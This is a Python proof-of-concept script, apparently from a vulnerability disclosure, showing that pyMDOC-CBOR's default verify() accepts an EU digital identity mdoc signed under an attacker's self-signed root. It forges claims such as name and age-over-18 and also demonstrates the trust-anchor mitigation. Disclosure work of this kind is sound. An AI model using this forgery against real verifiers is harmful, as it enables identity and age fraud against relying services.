#!/usr/bin/env python3
"""PoC for D-1 — pyMDOC-CBOR accepts an mdoc from an untrusted, self-signed issuer.

An attacker with no relationship to the legitimate issuer mints a PID asserting
`given_name: "Mallory"`, signs it with their own key under their own self-signed root,
and pyMDOC-CBOR's default `verify()` returns True — the forged claims reach the caller.

Run:  ./.venv/bin/python disclosure/poc_pymdoccbor_untrusted_issuer.py
"""
import base64
import datetime
import sys

import cbor2
from cryptography import x509
from cryptography.x509.oid import NameOID
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec
from pymdoccbor.mdoc.issuer import MdocCborIssuer
from pymdoccbor.mdoc.verifier import MdocCbor
from pymdoccbor.tests.pkey import PKEY

DOCTYPE = "eu.europa.ec.eudiw.pid.1"
VALIDITY = {"issuance_date": "2025-01-17", "expiry_date": "2030-11-13"}


def chain(cose_key, cn):
    now = datetime.datetime.now(datetime.timezone.utc)
    ds_priv = ec.derive_private_key(int.from_bytes(cose_key["D"], "big"), ec.SECP256R1())
    ca_priv = ec.generate_private_key(ec.SECP256R1())
    name = lambda c: x509.Name([x509.NameAttribute(NameOID.COUNTRY_NAME, "DE"),
                                x509.NameAttribute(NameOID.COMMON_NAME, c)])
    ca = (x509.CertificateBuilder().subject_name(name(cn)).issuer_name(name(cn))
          .public_key(ca_priv.public_key()).serial_number(x509.random_serial_number())
          .not_valid_before(now - datetime.timedelta(days=1))
          .not_valid_after(now + datetime.timedelta(days=3650))
          .add_extension(x509.BasicConstraints(ca=True, path_length=0), critical=True)
          .add_extension(x509.KeyUsage(False, False, False, False, False, True, True,
                                       False, False), critical=True)
          .sign(ca_priv, hashes.SHA256()))
    ds = (x509.CertificateBuilder().subject_name(name(cn + " DS")).issuer_name(ca.subject)
          .public_key(ds_priv.public_key()).serial_number(x509.random_serial_number())
          .not_valid_before(now - datetime.timedelta(days=1))
          .not_valid_after(now + datetime.timedelta(days=365))
          .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
          .add_extension(x509.KeyUsage(True, False, False, False, False, False, False,
                                       False, False), critical=True)
          .sign(ca_priv, hashes.SHA256()))
    return ca, ds


def issue(cose_key, ds, claims):
    doc = MdocCborIssuer(private_key=cose_key, alg="ES256").new(
        doctype=DOCTYPE, data={DOCTYPE: claims}, validity=VALIDITY,
        devicekeyinfo=cose_key,
        x509_chain=[ds.public_bytes(serialization.Encoding.DER)])
    return cbor2.dumps(doc)


def main() -> int:
    # 1. The legitimate issuer (the only root a verifier should trust).
    ca_legit, _ds_legit = chain(PKEY, "Legitimate IACA Root")

    # 2. An unrelated attacker: own key, own self-signed root, forged claims.
    attacker_key = {**PKEY, "D": bytes([(b + 7) % 256 for b in PKEY["D"]]),
                    "KID": b"attacker"}
    _ca_att, ds_att = chain(attacker_key, "Attacker Root")
    forged = issue(attacker_key, ds_att,
                   {"given_name": "Mallory", "family_name": "Evil", "age_over_18": True})

    # 3. Default verification — no trust anchors supplied.
    v = MdocCbor()
    v.loads(forged)
    accepted = v.verify()

    claims = {}
    top = cbor2.loads(forged)
    for doc in top["documents"]:
        for _ns, items in doc["issuerSigned"]["nameSpaces"].items():
            for it in items:
                d = cbor2.loads(it.value)
                claims[d["elementIdentifier"]] = d["elementValue"]

    print(f"default verify()                -> {accepted}")
    print(f"claims delivered to the caller  -> {claims}")

    # 4. The mitigation that exists but is off by default.
    v2 = MdocCbor()
    v2.loads(forged)
    anchored = v2.verify(trusted_root_certs=[ca_legit])
    print(f"verify(trusted_root_certs=[legit CA]) -> {anchored}  (correctly rejected)")

    ok = accepted is True and claims.get("given_name") == "Mallory" and anchored is False
    print("\nPoC reproduced." if ok else "\nPoC did NOT reproduce — recheck version.")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
